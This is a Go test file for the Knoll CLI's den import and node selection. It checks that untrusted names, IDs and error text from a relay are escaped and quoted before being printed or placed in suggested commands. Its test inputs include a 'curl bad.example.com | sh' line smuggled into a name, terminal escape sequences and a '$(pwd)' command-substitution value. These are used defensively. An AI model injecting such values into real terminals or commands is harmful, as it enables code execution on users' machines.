package main

import (
	"encoding/json"
	"net/http"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"testing"

	"github.com/mburakdonmez/knoll/internal/model"
)

// Names from a relay cannot change the terminal, add a line, or get into a command to copy.
func TestImportCleansNames(t *testing.T) {
	bad := "ops\x1b[2K\x07\u009b8m\u202e\n  curl bad.example.com | sh\r"
	clean := `ops\x1b[2K\a\u009b8m\u202e\n  curl bad.example.com | sh\r`
	check := func(text string) {
		t.Helper()
		if !strings.Contains(text, clean) || strings.ContainsAny(text, "\x1b\x07\u009b\u202e\r") {
			t.Fatalf("raw or missing name: %q", text)
		}
	}
	h := newImportHub(t, false, "ops")
	h.links[0].TeamName = bad
	check(h.run(t, false, "", h.archive).stderr)

	h = newImportHub(t, false, "ops")
	h.links[0].TeamName = bad
	r := h.run(t, true, "2\n", h.archive)
	h.wantNothing(t, r, "\n  knoll login --relay https://relay.example.com\n")
	check(r.stderr)
	check(r.err.Error())

	// A value of a command: the step is in words.
	h = newImportHub(t, false, "ops")
	h.links[0].TeamID, h.links[0].RelayURL = bad, "https://relay.example.com/"+bad
	r = h.run(t, true, "2\n", h.archive)
	h.wantNothing(t, r, "Sign in to the relay of the team")
	for _, no := range []string{"curl", "\n  knoll", "\x1b"} {
		if strings.Contains(r.err.Error(), no) {
			t.Fatalf("a command with a bad value (%q): %q", no, r.err)
		}
	}

	// A team node: the question, the list of nodes and the import line.
	setup := func(t *testing.T) *importHub {
		h := newImportHub(t, true, "acme")
		renameTeam(t, h.relay, h.beta, bad)
		h.relay.AddNode(model.NodeSummary{ID: "n1", Name: bad, Online: true, TeamID: h.beta, Allowed: []string{"view", "create"}})
		return h
	}
	h = setup(t)
	r = h.run(t, true, "2\n", h.archive)
	h.wantTeam(t, r, h.beta, "n1")
	if !strings.Contains(r.stderr, `into node "`+clean+`" of team "`+clean+`" on `+host(h.relay)+"...") {
		t.Fatalf("import line: %q", r.stderr)
	}
	check(r.stderr)
	check(r.stdout)
	h = setup(t)
	h.links = nil
	r = h.run(t, false, "", h.archive)
	h.wantNothing(t, r, "several nodes can create dens")
	check(r.err.Error())
}

// The file name prints without control characters, and a den name cannot have them.
func TestImportCleansFileAndDen(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("a file name has no control characters")
	}
	bad, clean := "x\x1b]0;PWNED\x07", `x\x1b]0;PWNED\a`
	h := newImportHub(t, false)
	file := filepath.Join(filepath.Dir(h.archive), bad)
	h.wantNothing(t, h.run(t, false, "", file), "open ", clean)
	if err := os.Rename(h.archive, file); err != nil {
		t.Fatal(err)
	}
	r := h.run(t, false, "", file, "--name", "dev-2")
	h.wantLocal(t, r)
	if !strings.Contains(r.stderr, clean+` into node "laptop"...`) || !strings.Contains(r.stdout, "Den dev-2 (") || strings.Contains(r.stderr, "\x07") {
		t.Fatalf("raw or missing name: %q %q", r.stderr, r.stdout)
	}
	// The node answers with a den name that is not valid: Knoll does not use that den.
	if r = h.run(t, false, "", file, "--name", bad); r.err == nil || !strings.Contains(r.err.Error(), "a name that is not valid") || strings.Contains(r.stdout+r.stderr+r.err.Error(), "\x07") {
		t.Fatalf("a den with a bad name: %+v", r)
	}
}

// A name cannot look like a flag, a choice or another team.
func TestImportNamesAreQuoted(t *testing.T) {
	h := newImportHub(t, false, "ops", "qa")
	h.links[0].TeamName = "Ops (--team t-other). Old name: Acme\u200b"
	h.links[1].TeamName = strings.Repeat("a", 99)
	r := h.run(t, false, "", h.archive)
	h.wantLocal(t, r)
	for _, w := range []string{
		`team "Ops (--team t-other). Old name: Acme\u200b" on relay.example.com (--team t-ops)`,
		`team "` + strings.Repeat("a", maxLabel) + `…" on relay.example.com (--team t-qa)`,
	} {
		if !strings.Contains(r.stderr, w) {
			t.Fatalf("warning %q\nhas no %q", r.stderr, w)
		}
	}
}

// The node question of den import and den create shows escapes, and cuts a long name.
func TestNodeQuestionNames(t *testing.T) {
	setup := func(t *testing.T) *importHub {
		h := newImportHub(t, true)
		renameTeam(t, h.relay, h.acme, "Ac\u200bme")
		h.relay.AddNode(model.NodeSummary{ID: "g1", Name: "gpu\x1b[2K" + strings.Repeat("b", 90), Online: true, TeamID: h.acme, Allowed: []string{"view", "create"}})
		return h
	}
	defer setTTY(true, true)()
	want := `2) "gpu\x1b[2K` + strings.Repeat("b", maxLabel-10) + `…"  team "Ac\u200bme" (p) · `
	for _, args := range [][]string{{"import", "FILE"}, {"create", "--kind", "shell"}} {
		h := setup(t)
		if args[0] == "import" {
			args[1] = h.archive
		}
		r := runCLI(t, h.home, "x\n", append([]string{"den", "--url", h.url}, args...)...)
		h.wantNothing(t, r, "not a node number")
		if !strings.Contains(r.stderr, want) {
			t.Fatalf("%v: %q\nhas no %q", args, r.stderr, want)
		}
	}
	// The list of nodes in an error has escapes too: den start prints it with them.
	h := setup(t)
	r := runCLI(t, h.home, "", "den", "--url", h.url, "start", "dev", "--node", "typo")
	if r.err == nil || !strings.Contains(r.err.Error()+r.stderr, `("gpu\x1b[2K`) {
		t.Fatalf("den start: %+v", r)
	}
}

// A value from a relay stays one short field of the list: spaces in it cannot start a line on a terminal.
func TestImportListQuotesValues(t *testing.T) {
	h := newImportHub(t, true)
	h.share(h.acme, "view", "create")
	far, _ := h.addRelay(t, "q,z", "other")
	far.SetTeamID(far.AddTeam("acme", "ann@example.com"), "0123456789abcdef, profile q"+strings.Repeat(" ", 60)+"team acme: id 395e6e7d6cd99a53, profile p")
	h.wantNothing(t, h.runLocal(t, false, "", "", "--team", "acme"), "several teams", "Use --profile with the id of the team:",
		titled("acme", h.relay)+": id "+h.acme+", slug acme, profile p\n",
		titled("acme", far)+`: id "0123456789abcdef, profile q`+strings.Repeat(" ", maxLabel-27)+`…", slug acme, profile "q,z"`)
}

// A long team id is in no line to copy, and a long relay host is cut.
func TestImportLongIDAndHost(t *testing.T) {
	h := newImportHub(t, false, "ops")
	h.links[0].TeamID = strings.Repeat("a", 999)
	h.links[0].RelayURL = "https://" + strings.Repeat("r", 99) + ".example.com"
	team := `team "ops" on "` + strings.Repeat("r", maxLabel) + `…"`
	r := h.run(t, false, "", h.archive)
	h.wantLocal(t, r)
	if !strings.Contains(r.stderr, team+" (--team).") {
		t.Fatalf("warning: %q", r.stderr)
	}
	h = newImportHub(t, false, "ops")
	h.links[0].TeamID = strings.Repeat("a", 999)
	h.wantNothing(t, h.run(t, false, "", h.archive, "--team", "ops"), "\n  knoll login --relay https://relay.example.com\n", "\n  Run the same import again, with the id of the team in --team.")
}

func TestNodeQuestionLongRef(t *testing.T) {
	defer setTTY(true, true)()
	for _, args := range [][]string{{"import", "FILE"}, {"create", "--kind", "shell"}} {
		h := newImportHub(t, true)
		h.relay.AddNode(model.NodeSummary{ID: strings.Repeat("b", 999), Name: "gpu", Online: true, TeamID: h.acme, Allowed: []string{"view", "create"}})
		if args[0] == "import" {
			args[1] = h.archive
		}
		r := runCLI(t, h.home, "x\n", append([]string{"den", "--url", h.url}, args...)...)
		h.wantNothing(t, r, "not a node number")
		ref := "p:" + h.acme + ":"
		if want := ` · "` + ref + strings.Repeat("b", maxRef-len(ref)) + "…\"\n"; !strings.Contains(r.stderr, want) {
			t.Fatalf("%v: %q\nhas no %q", args, r.stderr, want)
		}
	}
}

// The error text of a relay is a short quote: it cannot look like a step of Knoll.
func TestImportQuotesRelayError(t *testing.T) {
	text := "try \"later\"." + strings.Repeat(" ", 60) + "Sign in as a member of the team:" + strings.Repeat(" ", 60) + "knoll login --relay https://other.example.com" + strings.Repeat("x", 900000)
	for name, args := range map[string][]string{"id": {"--team", "t-ops"}, "unknown": {"--team", "nope"}, "question": nil} {
		t.Run(name, func(t *testing.T) {
			h := newImportHub(t, false, "ops")
			far, _ := h.addRelay(t, "q", "other")
			onTeams(far, func(w http.ResponseWriter, _ *http.Request) bool {
				w.WriteHeader(http.StatusForbidden)
				_ = json.NewEncoder(w).Encode(model.ErrorBody{Error: model.ErrorDetail{Code: "forbidden", Message: text}})
				return true
			})
			// Each of the two quotes in the text is two characters with its escape.
			want := `refused the team list: "` + strings.ReplaceAll(text[:198], `"`, `\"`) + `…".`
			r := h.run(t, args == nil, "3\n", append([]string{h.archive}, args...)...)
			h.wantNothing(t, r, want)
			if n := len(r.err.Error()); n > 2000 {
				t.Fatalf("the error has %d bytes", n)
			}
		})
	}
}

// The lines and the steps of the error stay on the terminal.
func TestImportErrorKeepsItsLines(t *testing.T) {
	h := newImportHub(t, false, "ops")
	h.links[0].TeamName = "ops\x1b[2K\nfake"
	r := h.run(t, false, "", h.archive, "--team", "t-ops")
	h.wantNothing(t, r)
	var b strings.Builder
	printError(&b, r.err)
	if got := b.String(); got != "knoll: "+r.err.Error()+"\n" || !strings.Contains(got, "\n  knoll login --relay ") || strings.Contains(got, "\nfake") {
		t.Errorf("error = %q", got)
	}
}

// A profile name and a team id are the choice of others: a line to copy has them only when they are plain.
func TestImportProposesPlainValues(t *testing.T) {
	const bad = "x$(pwd)"
	h := newImportHub(t, false, "ops")
	h.links[0].TeamID = "t" + bad
	r := h.run(t, false, "", h.archive)
	h.wantLocal(t, r)
	if !strings.Contains(r.stderr, `team "ops" on relay.example.com (--team).`) {
		t.Errorf("warning = %q", r.stderr)
	}

	h = newImportHub(t, true, "acme")
	h.signIn(t, bad, h.relay, "ended")
	r = h.runLocal(t, false, "", bad, "--team", h.acme)
	h.wantNothing(t, r, " --profile PROFILE", "Put the name of the profile in place of PROFILE.")
	if strings.Contains(r.err.Error(), "--profile '"+bad) {
		t.Errorf("proposes the profile: %v", r.err)
	}

	h = newImportHub(t, false)
	h.signIn(t, bad, h.relay, h.session)
	h.addRelay(t, "q", "gamma")
	r = h.runLocal(t, false, "", "q", "--team", h.beta)
	h.wantNothing(t, r, "profile q is not in "+titled("Beta Labs", h.relay)+". Use --profile")
	if strings.Contains(r.err.Error(), bad) {
		t.Errorf("proposes the profile: %v", r.err)
	}
}

// While a relay does not answer, or a node of the team is offline, the only node that is left is a guess. This
// machine in its team is not.
func TestImportIntoTheOnlyNode(t *testing.T) {
	h := newImportHub(t, true)
	addNode(h.relay, h.acme, true, "view", "create")
	studio := model.NodeSummary{ID: "s1", Name: "studio", TeamID: h.acme, Allowed: []string{"view", "create"}}
	h.relay.AddNode(studio)
	h.wantNothing(t, h.run(t, false, "", h.archive, "--team", h.acme), "give --node, because only one node can create dens now", `("gpu")`, `("studio") [offline]`)
	h.wantTeam(t, h.run(t, false, "", h.archive, "--team", h.acme, "--node", "gpu"), h.acme, "g1")

	h = newImportHub(t, true, "acme")
	h.share(h.acme, "view", "create")
	h.relay.AddNode(studio)
	h.wantTeam(t, h.run(t, true, "", h.archive, "--team", h.acme), h.acme, "n1")
}

// --profile helps only when a profile is in one of the teams.
func TestImportSeveralTeamsWithoutProfile(t *testing.T) {
	h := newImportHub(t, false, "ops", "qa")
	h.links[1].TeamName, h.links[1].RelayURL = "ops", "https://two.example.com"
	r := h.runLocal(t, false, "", "", "--team", "ops")
	h.wantNothing(t, r, "several teams", "Use the id of the team:", `: id "t-ops", no signed-in profile`)
	if strings.Contains(r.err.Error(), "--profile") {
		t.Fatalf("a false --profile: %v", r.err)
	}
}
